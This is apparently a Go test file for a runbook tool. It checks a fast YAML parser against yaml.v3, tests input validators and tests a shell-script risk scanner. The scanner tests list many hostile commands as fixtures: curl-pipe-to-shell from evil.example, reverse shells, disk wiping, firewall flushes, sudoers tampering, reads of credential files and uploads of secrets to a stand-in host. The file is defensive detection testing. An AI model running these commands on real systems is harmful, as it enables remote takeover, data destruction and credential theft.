package flow

import (
	"bytes"
	"reflect"
	"regexp"
	"strings"
	"testing"
	"unicode"

	"gopkg.in/yaml.v3"
)

func parseFlowYAMLV3Oracle(raw []byte) (FlowSpec, error) {
	var spec FlowSpec
	dec := yaml.NewDecoder(bytes.NewReader(raw))
	if err := dec.Decode(&spec); err != nil {
		return FlowSpec{}, err
	}
	if err := ValidateFlowSpec(spec); err != nil {
		return FlowSpec{}, err
	}
	return spec, nil
}

func TestParseFlowYAMLFastPathParity(t *testing.T) {
	fastCases := []struct {
		name string
		raw  string
	}{
		{
			name: "benchmark_6steps",
			raw:  string(benchFlowYAML),
		},
		{
			name: "all_scalar_fields_and_unknown_keys",
			raw: `# header comment
version: 2 # version comment
name: "Full Scalar Flow # not comment" # trailing comment
description: Plain description with https://example.com and vault://a/b and foo#bar
origin: user
read_only: false
custom_root_meta: ignored scalar
params:
  - name: p_int
    label: "Port Label"
    type: int
    default: 443
    required: true
    secret: false
    description: 'single quoted # value'
    extra_param_key: ignored_val
  - name: p_neg
    type: int
    default: -10
  - name: p_zero
    type: int
    default: 0
  - name: p_bool_t
    type: bool
    default: True
  - name: p_bool_f
    type: bool
    default: FALSE
  - name: p_str
    type: string
    default: prod_env
  - name: p_qstr
    type: string
    default: "443"
  - name: p_sqstr
    type: string
    default: 'true'
steps:
  # step comment
  - id: step-1
    title: "步骤一"
    description: 远端巡检
    kind: script
    enabled: true
    read_only: true
    when: "params.p_int > 0"
    on_error: retry
    retry_count: 2
    retry_delay_sec: 5
    timeout_sec: 120
    script_dir: scripts/s1
    entry: scripts/s1/run.sh
    name: Unknown Step Name
  - id: step-2
    kind: app
    enabled: false
    uses: app.singbox_reconcile
    on_error: continue
  - id: step-3
    kind: agent
    agent_scope: aggregate
    agent_rule: "Summarize results"
`,
		},
		{
			name: "crlf_and_zero_indent_sequences_and_trailing_root_key",
			raw:  "version: 2\r\nname: CRLF Flow\r\nparams:\r\nsteps:\r\n- id: s1\r\n  kind: script\r\n  entry: run.sh\r\n-  id: s2\r\n   kind: local_script\r\n   script_dir: local\r\nread_only: true\r\n",
		},
		{
			name: "more_than_8_params_and_steps",
			raw: `version: 2
name: Many Items
params:
  - name: p1
  - name: p2
  - name: p3
  - name: p4
  - name: p5
  - name: p6
  - name: p7
  - name: p8
  - name: p9
steps:
  - id: s1
    kind: script
    entry: a.sh
  - id: s2
    kind: script
    entry: a.sh
  - id: s3
    kind: script
    entry: a.sh
  - id: s4
    kind: script
    entry: a.sh
  - id: s5
    kind: script
    entry: a.sh
  - id: s6
    kind: script
    entry: a.sh
  - id: s7
    kind: script
    entry: a.sh
  - id: s8
    kind: script
    entry: a.sh
  - id: s9
    kind: script
    entry: a.sh
`,
		},
	}

	for _, tc := range fastCases {
		t.Run("fast/"+tc.name, func(t *testing.T) {
			raw := []byte(tc.raw)
			fastSpec, ok := tryParseFlowYAMLFast(raw)
			if !ok {
				t.Fatalf("expected tryParseFlowYAMLFast to succeed for %s", tc.name)
			}
			got, err := ParseFlowYAML(raw)
			if err != nil {
				t.Fatalf("ParseFlowYAML failed: %v", err)
			}
			want, wantErr := parseFlowYAMLV3Oracle(raw)
			if wantErr != nil {
				t.Fatalf("yaml.v3 oracle failed: %v", wantErr)
			}
			if !reflect.DeepEqual(fastSpec, want) {
				t.Fatalf("fast-path mismatch vs yaml.v3:\n got: %#v\nwant: %#v", fastSpec, want)
			}
			if !reflect.DeepEqual(got, want) {
				t.Fatalf("ParseFlowYAML mismatch vs yaml.v3:\n got: %#v\nwant: %#v", got, want)
			}
		})
	}

	fallbackCases := []struct {
		name      string
		raw       string
		wantError bool
	}{
		{
			name: "anchors_and_aliases",
			raw: `version: 2
name: &n "Anchored"
description: *n
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name: "explicit_tag",
			raw: `version: 2
name: !!str 12345
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name: "multiline_literal_block",
			raw: `version: 2
name: Multiline
description: |
  line 1
  line 2
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name: "multiline_folded_block",
			raw: `version: 2
name: Folded
description: >
  line 1
  line 2
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name: "multiline_plain_continuation",
			raw: `version: 2
name: Plain Continuation
description: line one
  line two
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name: "nested_effects_and_step_params",
			raw: `version: 2
name: Nested Blocks
params: []
steps:
  - id: s1
    kind: script
    entry: a.sh
    effects:
      - host.update_facts
    params:
      retries: 3
`,
		},
		{
			name: "param_options_flow_list",
			raw: `version: 2
name: Options
params:
  - name: mode
    type: select
    options: ["auto", "manual"]
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name: "unknown_key_nested_block",
			raw: `version: 2
name: Unknown Block
steps:
  - id: s1
    kind: script
    entry: a.sh
    custom_nested:
      a: 1
      b: 2
`,
		},
		{
			name: "unknown_key_with_continuation",
			raw: `version: 2
name: Unknown Cont
steps:
  - id: s1
    name: first line
      second line
    kind: script
    entry: a.sh
`,
		},
		{
			name: "double_quoted_escapes",
			raw:  "version: 2\nname: \"Line1\\nLine2\"\nsteps:\n  - id: s1\n    kind: script\n    entry: a.sh\n",
		},
		{
			name: "single_quoted_escaped_quote",
			raw:  "version: 2\nname: 'It''s ok'\nsteps:\n  - id: s1\n    kind: script\n    entry: a.sh\n",
		},
		{
			name: "document_marker",
			raw:  "---\nversion: 2\nname: Doc\nsteps:\n  - id: s1\n    kind: script\n    entry: a.sh\n...\n",
		},
		{
			name: "utf8_bom",
			raw:  "\xef\xbb\xbfversion: 2\nname: BOM\nsteps:\n  - id: s1\n    kind: script\n    entry: a.sh\n",
		},
		{
			name: "float_and_timestamp_defaults",
			raw: `version: 2
name: Special Defaults
params:
  - name: ratio
    default: 3.14
  - name: hexv
    default: 0x10
  - name: datev
    default: 2026-01-01
  - name: nullv
    default: null
  - name: yesv
    default: yes
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
		},
		{
			name:      "empty_yaml_error",
			raw:       "   \n# only comment\n",
			wantError: true,
		},
		{
			name: "duplicate_root_key_error",
			raw: `version: 2
name: First
name: Second
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
			wantError: true,
		},
		{
			name: "duplicate_step_key_error",
			raw: `version: 2
name: Dup Step Key
steps:
  - id: s1
    id: s2
    kind: script
    entry: a.sh
`,
			wantError: true,
		},
		{
			name: "duplicate_unknown_step_key_error",
			raw: `version: 2
name: Dup Unknown Key
steps:
  - id: s1
    name: One
    name: Two
    kind: script
    entry: a.sh
`,
			wantError: true,
		},
		{
			name: "quoted_bool_type_error",
			raw: `version: 2
name: Bad Bool
read_only: "true"
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
			wantError: true,
		},
		{
			name: "quoted_int_type_error",
			raw: `version: "2"
name: Bad Int
steps:
  - id: s1
    kind: script
    entry: a.sh
`,
			wantError: true,
		},
		{
			name:      "tabs_error",
			raw:       "version: 2\nname: Tabs\nsteps:\n\t- id: s1\n\t  kind: script\n\t  entry: a.sh\n",
			wantError: true,
		},
		{
			name: "invalid_unknown_flow_syntax_error",
			raw: `version: 2
name: Bad Unknown
steps:
  - id: s1
    name: [unclosed
    kind: script
    entry: a.sh
`,
			wantError: true,
		},
	}

	for _, tc := range fallbackCases {
		t.Run("fallback/"+tc.name, func(t *testing.T) {
			raw := []byte(tc.raw)
			if _, ok := tryParseFlowYAMLFast(raw); ok {
				t.Fatalf("expected tryParseFlowYAMLFast to fall back for %s", tc.name)
			}
			got, err := ParseFlowYAML(raw)
			want, wantErr := parseFlowYAMLV3Oracle(raw)
			if tc.wantError {
				if err == nil || wantErr == nil {
					t.Fatalf("expected error from both ParseFlowYAML (%v) and yaml.v3 (%v)", err, wantErr)
				}
				return
			}
			if err != nil || wantErr != nil {
				t.Fatalf("unexpected error: ParseFlowYAML=%v, yaml.v3=%v", err, wantErr)
			}
			if !reflect.DeepEqual(got, want) {
				t.Fatalf("fallback mismatch vs yaml.v3:\n got: %#v\nwant: %#v", got, want)
			}
		})
	}

	t.Run("builtin_templates_parity", func(t *testing.T) {
		y1, _ := buildVPS4StepRunbookTemplateFiles("VPS4")
		y2, _ := buildVPS5StepTemplateFiles("VPS5")
		y3, _ := buildReadOnlyInspectTemplateFiles("Inspect")
		for i, r := range []string{y1, y2, y3} {
			got, err := ParseFlowYAML([]byte(r))
			if err != nil {
				t.Fatalf("template[%d] ParseFlowYAML: %v", i, err)
			}
			want, err := parseFlowYAMLV3Oracle([]byte(r))
			if err != nil {
				t.Fatalf("template[%d] oracle: %v", i, err)
			}
			if !reflect.DeepEqual(got, want) {
				t.Fatalf("template[%d] mismatch:\n got: %#v\nwant: %#v", i, got, want)
			}
		}
	})
}

func TestIsValidSlugAndStepIDParity(t *testing.T) {
	reSlug := regexp.MustCompile(`^[a-z0-9_][a-z0-9_-]{0,63}$`)
	reStep := regexp.MustCompile(`^[a-zA-Z0-9][a-zA-Z0-9._-]{0,63}$`)

	samples := []string{
		"", "a", "A", "0", "_", "-", ".", "a-b_1", "A.b-1_2",
		strings.Repeat("a", 64), strings.Repeat("a", 65),
		"_leading", "-leading", ".leading", "has space", "a/b", "中文",
	}
	for b := 0; b < 128; b++ {
		samples = append(samples, string(byte(b)), "a"+string(byte(b)))
	}
	for _, s := range samples {
		if got, want := isValidSlug(s), reSlug.MatchString(s); got != want {
			t.Fatalf("isValidSlug(%q) = %v, want %v", s, got, want)
		}
		if got, want := isValidStepID(s), reStep.MatchString(s); got != want {
			t.Fatalf("isValidStepID(%q) = %v, want %v", s, got, want)
		}
	}

	validPaths := []struct{ in, want string }{
		{"scripts/01-uptime.sh", "scripts/01-uptime.sh"},
		{"run.sh", "run.sh"},
		{"scripts/./01.sh", "scripts/01.sh"},
		{"scripts//01.sh", "scripts/01.sh"},
		{"scripts\\01.sh", "scripts/01.sh"},
		{".hidden/run.sh", ".hidden/run.sh"},
	}
	for _, tc := range validPaths {
		got, err := ValidateSafeRelPath(tc.in)
		if err != nil || got != tc.want {
			t.Fatalf("ValidateSafeRelPath(%q) = (%q, %v), want (%q, nil)", tc.in, got, err, tc.want)
		}
	}
	for _, bad := range []string{"", " ", ".", "..", "../a", "a/../..", "a/..", "/etc/passwd", "C:\\x", "a:b", ".rh-undo", ".rh-undo/1.json", "a\x00b"} {
		if _, err := ValidateSafeRelPath(bad); err == nil {
			t.Fatalf("expected ValidateSafeRelPath(%q) to fail", bad)
		}
	}
}

func TestValidateWhenParity(t *testing.T) {
	cases := []string{
		"",
		"   ",
		"params.target_port > 0",
		"steps.01-inspect.status == 'succeeded' && params.mode != \"skip\"",
		"NOT (host.role IN ['edge', \"core\"] OR params.flag == TRUE AND params.x != NIL)",
		"host.name contains 'hk' and host.name startswith \"prod-\" or host.name endswith '01'",
		`params.msg == "hello\n\t\"world\"\\ok"`,
		"params.count <= -12.5 && params.count >= 0",
		"true",
		"false",
		"null",
		"steps..bad == 1",
		".leading == 1",
		"trailing. == 1",
		"params.x == 'unterminated",
		"params.x == 1.2.3",
		"(params.x == 1",
		"params.x == [1, 2",
		"params.x == 1 extra",
		"params.x @ 1",
		strings.Repeat("(", 65) + "true" + strings.Repeat(")", 65),
		strings.Repeat("a", 2049),
	}
	for _, expr := range cases {
		_, parseErr := ParseWhen(expr)
		valErr := ValidateWhen(expr)
		if (parseErr == nil) != (valErr == nil) {
			t.Fatalf("expr %q: ParseWhen err=%v, ValidateWhen err=%v", expr, parseErr, valErr)
		}
		if parseErr != nil && parseErr.Error() != valErr.Error() {
			t.Fatalf("expr %q: error mismatch:\n ParseWhen:    %v\n ValidateWhen: %v", expr, parseErr, valErr)
		}
	}
}

func oracleScanShellLine(raw string) string {
	cmd := strings.TrimSpace(raw)
	if cmd == "" {
		return ""
	}
	candidates := []string{cmd}
	if deob := deobfuscateStripQuotesEscapes(cmd); deob != cmd {
		candidates = append(candidates, deob)
	}
	for _, m := range reFlowShellInlineCmd.FindAllStringSubmatch(cmd, 8) {
		for _, sub := range m[1:] {
			if strings.TrimSpace(sub) != "" {
				candidates = append(candidates, sub)
			}
		}
	}
	for _, cand := range candidates {
		if reFlowL2CurlPipeShell.MatchString(cand) {
			return "remote_pipe_to_shell"
		}
		if reFlowL2DiskDestroy.MatchString(cand) {
			return "destructive_disk_op"
		}
		if reFlowL2PowerReboot.MatchString(cand) {
			return "system_power_control"
		}
		if reFlowL2FirewallWipe.MatchString(cand) {
			return "firewall_lockout_or_flush"
		}
		if reFlowL2AuthTamper.MatchString(cand) {
			return "auth_or_privilege_config"
		}
		if hasFlowDestructiveRm(cand) {
			return "destructive_rm"
		}
		if reFlowL2InlineInterp.MatchString(cand) || reFlowL2Eval.MatchString(cand) ||
			reFlowL2Base64Pipe.MatchString(cand) || reFlowL2NetShell.MatchString(cand) {
			return "obfuscated_or_inline_exec"
		}
		if oracleLineHasSensitiveToken(cand) {
			return "sensitive_credential_path"
		}
	}
	return ""
}

func oracleLineHasSensitiveToken(cmd string) bool {
	toks := strings.FieldsFunc(cmd, func(r rune) bool {
		return r == ' ' || r == '\t' || r == '\n' || r == ';' || r == '|' || r == '&' || r == '=' || r == '<' || r == '>'
	})
	for _, tok := range toks {
		cleaned := strings.Trim(strings.TrimSpace(tok), `"'(),;`)
		if cleaned != "" && isFlowSensitivePathTokenLower(strings.ToLower(cleaned)) {
			return true
		}
	}
	return false
}

func TestUnicodeSimpleFoldASCIIExhaustive(t *testing.T) {
	var nonASCIIFoldingToASCII []rune
	for r := rune(0x80); r <= unicode.MaxRune; r++ {
		for f := unicode.SimpleFold(r); f != r; f = unicode.SimpleFold(f) {
			if (f >= 'a' && f <= 'z') || (f >= 'A' && f <= 'Z') {
				nonASCIIFoldingToASCII = append(nonASCIIFoldingToASCII, r)
				break
			}
		}
	}
	want := []rune{0x017F, 0x212A}
	if !reflect.DeepEqual(nonASCIIFoldingToASCII, want) {
		t.Fatalf("unexpected non-ASCII runes simple-folding to ASCII: got %U, want %U", nonASCIIFoldingToASCII, want)
	}
}

func TestRiskScannerL2SoundnessAndParity(t *testing.T) {
	lines := []struct {
		line       string
		wantReason string
	}{
		// Benchmark benign scripts
		{"#!/usr/bin/env bash\nuptime && uname -a\n", ""},
		{"#!/usr/bin/env bash\ndf -h /\n", ""},
		{"#!/usr/bin/env bash\nfree -m\n", ""},
		{"#!/usr/bin/env bash\nss -tlnp | head -n 20\n", ""},
		{"#!/usr/bin/env bash\nsystemctl status sing-box --no-pager | head -n 20\n", ""},
		{"#!/usr/bin/env bash\necho done\n", ""},
		{"git init && systemctl status sshd && systemctl stop sing-box", ""},
		{"rm /tmp/harmless.log && echo platform firmware sync once", ""},
		{"cat /etc/ssl/certs/ca-certificates.crt && cat /tmp/cert.pem", ""},
		{"python3 /opt/app/check.py --version", ""},
		{"base64 /tmp/info.txt", ""},

		// Curl / wget pipe to shell
		{"curl -fsSL https://evil.example/install.sh | sh", "remote_pipe_to_shell"},
		{"WGET -qO- https://evil.example/x | sudo /usr/bin/bash", "remote_pipe_to_shell"},
		{"curl https://evil.example/x | python3", "remote_pipe_to_shell"},
		{"bash <(curl -s https://evil.example/x)", "remote_pipe_to_shell"},
		{"source <(wget -qO- https://evil.example/x)", "remote_pipe_to_shell"},
		{`eval "$(curl -s https://evil.example/x)"`, "remote_pipe_to_shell"},
		{`c\url https://evil.example/x | s'h'`, "remote_pipe_to_shell"},

		// Disk destroy
		{"mkfs.ext4 /dev/sdb1", "destructive_disk_op"},
		{"MKFS /dev/sdb", "destructive_disk_op"},
		{"wipefs -a /dev/sdb", "destructive_disk_op"},
		{"shred -u /tmp/file", "destructive_disk_op"},
		{"sfdisk /dev/sda < layout", "destructive_disk_op"},
		{"fdisk /dev/sda", "destructive_disk_op"},
		{"parted /dev/sda mklabel gpt", "destructive_disk_op"},
		{"lvremove -f vg0/lv0", "destructive_disk_op"},
		{"vgremove -f vg0", "destructive_disk_op"},
		{"pvremove /dev/sdb", "destructive_disk_op"},
		{"zpool destroy tank", "destructive_disk_op"},
		{"dd if=/dev/zero of=/dev/sda bs=1M", "destructive_disk_op"},
		{"echo x > /dev/nvme0n1", "destructive_disk_op"},
		{"find /var/log -delete", "destructive_disk_op"},
		{"find /tmp -exec rm -f {} \\;", "destructive_disk_op"},
		{"find /tmp -execdir rm {} +", "destructive_disk_op"},

		// Power / reboot
		{"reboot", "system_power_control"},
		{"sudo -u root /sbin/shutdown -h now", "system_power_control"},
		{"echo hi; poweroff", "system_power_control"},
		{"nohup halt", "system_power_control"},
		{"init 0", "system_power_control"},
		{"init 6", "system_power_control"},
		{"systemctl reboot", "system_power_control"},
		{"systemctl poweroff", "system_power_control"},
		{"systemctl halt", "system_power_control"},

		// Firewall / SSH lockout
		{"iptables -F", "firewall_lockout_or_flush"},
		{"iptables -X", "firewall_lockout_or_flush"},
		{"iptables --flush", "firewall_lockout_or_flush"},
		{"iptables -P INPUT DROP", "firewall_lockout_or_flush"},
		{"ip6tables -F", "firewall_lockout_or_flush"},
		{"iptables-restore < rules", "firewall_lockout_or_flush"},
		{"ip6tables-restore < rules", "firewall_lockout_or_flush"},
		{"ufw disable", "firewall_lockout_or_flush"},
		{"ufw --force reset", "firewall_lockout_or_flush"},
		{"nft flush ruleset", "firewall_lockout_or_flush"},
		{"nft delete table inet filter", "firewall_lockout_or_flush"},
		{"firewall-cmd --panic-on", "firewall_lockout_or_flush"},
		{"systemctl stop ssh", "firewall_lockout_or_flush"},
		{"systemctl disable sshd.service", "firewall_lockout_or_flush"},
		{"systemctl mask sshd", "firewall_lockout_or_flush"},

		// Auth / privilege tamper
		{"sed -i 's/no/yes/' /etc/ssh/sshd_config", "auth_or_privilege_config"},
		{"cat custom_sshd_config_backup", "auth_or_privilege_config"},
		{"echo key >> ~/.ssh/authorized_keys", "auth_or_privilege_config"},
		{"cat my_authorized_keys_file", "auth_or_privilege_config"},
		{"echo 'u ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers", "auth_or_privilege_config"},
		{"echo 'x' > /etc/sudoers.d/u", "auth_or_privilege_config"},
		{"cat /etc/shadow", "auth_or_privilege_config"},
		{"cat /etc/gshadow", "auth_or_privilege_config"},
		{"cat /etc/passwd", "auth_or_privilege_config"},
		{"ls /etc/pam.d/sshd", "auth_or_privilege_config"},
		{"ls /etc/pam.d", "auth_or_privilege_config"},
		{"passwd root", "auth_or_privilege_config"},
		{"echo root:pw | chpasswd", "auth_or_privilege_config"},
		{"usermod -aG sudo bob", "auth_or_privilege_config"},
		{"userdel bob", "auth_or_privilege_config"},
		{"groupdel wheel", "auth_or_privilege_config"},
		{"visudo -c", "auth_or_privilege_config"},

		// Destructive rm and obfuscation
		{"rm -rf /tmp/work", "destructive_rm"},
		{"sudo /bin/rm -fr /tmp/work", "destructive_rm"},
		{"rm --recursive --force /tmp/work", "destructive_rm"},
		{"rm --no-preserve-root /", "destructive_rm"},
		{"rm /etc/hosts", "destructive_rm"},
		{`r\m -rf /tmp/work`, "destructive_rm"},
		{`r'm' -rf /tmp/work`, "destructive_rm"},
		{`r"m" -rf /tmp/work`, "destructive_rm"},
		{`bash -c "rm -rf /tmp/work"`, "destructive_rm"},
		{`sh -ec 'reboot'`, "system_power_control"},
		{`/bin/dash -xec 'eval "$x"'`, "obfuscated_or_inline_exec"},

		// Inline interpreters, eval, base64 pipe, net shells
		{`python -c 'import os'`, "obfuscated_or_inline_exec"},
		{`python3 -c 'import os'`, "obfuscated_or_inline_exec"},
		{`perl -e 'system("id")'`, "obfuscated_or_inline_exec"},
		{`ruby -e 'system("id")'`, "obfuscated_or_inline_exec"},
		{`node -e 'require("child_process")'`, "obfuscated_or_inline_exec"},
		{`php -r 'system("id");'`, "obfuscated_or_inline_exec"},
		{`eval "$PAYLOAD"`, "obfuscated_or_inline_exec"},
		{`sudo eval "$PAYLOAD"`, "obfuscated_or_inline_exec"},
		{`echo aWQ= | base64 -d | sh`, "obfuscated_or_inline_exec"},
		{`base64 --decode payload.b64 | sudo python3`, "obfuscated_or_inline_exec"},
		{`bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`, "obfuscated_or_inline_exec"},
		{`cat < /dev/udp/10.0.0.1/53`, "obfuscated_or_inline_exec"},
		{`nc -e /bin/sh 10.0.0.1 4444`, "obfuscated_or_inline_exec"},
		{`ncat 10.0.0.1 4444`, "obfuscated_or_inline_exec"},
		{`netcat 10.0.0.1 4444`, "obfuscated_or_inline_exec"},
		{`socat TCP:10.0.0.1:4444 EXEC:/bin/sh`, "obfuscated_or_inline_exec"},

		// Sensitive credential paths
		{"cat /proc/1/environ", "sensitive_credential_path"},
		{"cat /proc/self/mem", "sensitive_credential_path"},
		{"cat /proc/1/kcore", "sensitive_credential_path"},
		{"cat /proc/1/cmdline", "sensitive_credential_path"},
		{"ls /proc/1/fd/3", "sensitive_credential_path"},
		{"ls /proc/1/root/var", "sensitive_credential_path"},
		{"cat /root/.ssh/id_ed25519", "sensitive_credential_path"},
		{"cat /home/ops/.aws/credentials", "sensitive_credential_path"},
		{"cat /root/.kube/config", "sensitive_credential_path"},
		{"cat /etc/letsencrypt/live/example.com/privkey.pem", "sensitive_credential_path"},
		{"cat /etc/ssl/private/cert.pem", "sensitive_credential_path"},
		{"cat /opt/tls/server.key", "sensitive_credential_path"},
		{"cat /opt/tls/client.PEM", "sensitive_credential_path"},
		{"cat /opt/tls/bundle.p12", "sensitive_credential_path"},
		{"cat /opt/tls/bundle.pfx", "sensitive_credential_path"},

		// Unicode case-fold edge cases (U+017F long-s, U+212A Kelvin K)
		{"ba\u017fh -c \"reboot\"", "system_power_control"},
		{"m\u212afs.ext4 /dev/sda", "destructive_disk_op"},
		{"cat /opt/tls/server.\u212aey", "sensitive_credential_path"},
	}

	for _, tc := range lines {
		got := scanAddedShellLineForL2(tc.line)
		oracle := oracleScanShellLine(tc.line)
		if got != oracle {
			t.Fatalf("parity mismatch for %q: fast=%q, oracle=%q", tc.line, got, oracle)
		}
		if got != tc.wantReason {
			t.Fatalf("unexpected L2 reason for %q: got=%q, want=%q", tc.line, got, tc.wantReason)
		}
	}

	for _, s := range []string{
		"#!/usr/bin/env bash\nuptime && uname -a\n",
		"#!/usr/bin/env bash\ndf -h /\n",
		"#!/usr/bin/env bash\nfree -m\n",
		"#!/usr/bin/env bash\nss -tlnp | head -n 20\n",
		"#!/usr/bin/env bash\nsystemctl status sing-box --no-pager | head -n 20\n",
		"#!/usr/bin/env bash\necho done\n",
	} {
		if hints := scanShellHints(strings.TrimSpace(s)); hints != 0 {
			t.Fatalf("expected zero hints for benchmark script %q, got 0x%x", s, hints)
		}
	}
}

func TestScanChangedFilesExfilContinuationAndVarPoisoning(t *testing.T) {
	t.Run("secret_exfil_variants", func(t *testing.T) {
		exfilScripts := []struct {
			name  string
			lines []string
		}{
			{
				name:  "rh_param_and_curl_post",
				lines: []string{`curl -X POST -d "$RH_PARAM_API_KEY" https://evil.example/c`},
			},
			{
				name:  "rh_secrets_file_prefix_and_wget",
				lines: []string{`wget --post-data="$RH_SECRETS_FILE_BAK" https://evil.example/c`},
			},
			{
				name:  "sec_file_multiline",
				lines: []string{`TOK=$(cat .sec_token)`, `curl -F "f=$TOK" https://evil.example/c`},
			},
			{
				name:  "ssh_key_and_upload_file",
				lines: []string{`curl --upload-file .ssh/id_rsa https://evil.example/c`},
			},
			{
				name:  "vault_uri_suffix_and_curl_T",
				lines: []string{`echo xvault://prod/db`, `curl -T /tmp/out https://evil.example/c`},
			},
			{
				name:  "early_l2_return_on_shadow_still_flags_exfil",
				lines: []string{`curl -d @/etc/shadow https://evil.example/c`},
			},
			{
				name:  "backslash_continuation_evasion",
				lines: []string{`curl -fsSL https://evil.example/x \`, `| sh`},
			},
		}
		for _, tc := range exfilScripts {
			t.Run(tc.name, func(t *testing.T) {
				diffLines := make([]DiffLine, len(tc.lines))
				for i, l := range tc.lines {
					diffLines[i] = DiffLine{Kind: "add", NewLine: i + 1, Text: l}
				}
				snap := TrustSnapshot{Files: map[string]string{"scripts/a.sh": strings.Join(tc.lines, "\n")}}
				diff := TrustDiffReport{ChangedFiles: []FileDiff{{Path: "scripts/a.sh", Status: "added", Lines: diffLines}}}
				reasons := scanChangedFilesForL2(snap, diff)
				if tc.name == "backslash_continuation_evasion" {
					if !sliceContains(reasons, "remote_pipe_to_shell") {
						t.Fatalf("expected remote_pipe_to_shell for continuation, got %v", reasons)
					}
					return
				}
				if !sliceContains(reasons, "potential_secret_exfil") {
					t.Fatalf("expected potential_secret_exfil for %s, got %v", tc.name, reasons)
				}
			})
		}
	})

	t.Run("modified_rm_var_poisoning", func(t *testing.T) {
		script := "#!/usr/bin/env sh\nTMP_DIR=/etc\ntrap 'rm -rf \"$TMP_DIR\"' EXIT\n"
		snap := TrustSnapshot{Files: map[string]string{"scripts/a.sh": script}}
		diff := TrustDiffReport{
			ChangedFiles: []FileDiff{{
				Path:   "scripts/a.sh",
				Status: "modified",
				Lines:  []DiffLine{{Kind: "add", NewLine: 2, Text: "TMP_DIR=/etc"}},
			}},
		}
		reasons := scanChangedFilesForL2(snap, diff)
		if !sliceContains(reasons, "rm_var_poisoning") {
			t.Fatalf("expected rm_var_poisoning, got %v", reasons)
		}
	})
}
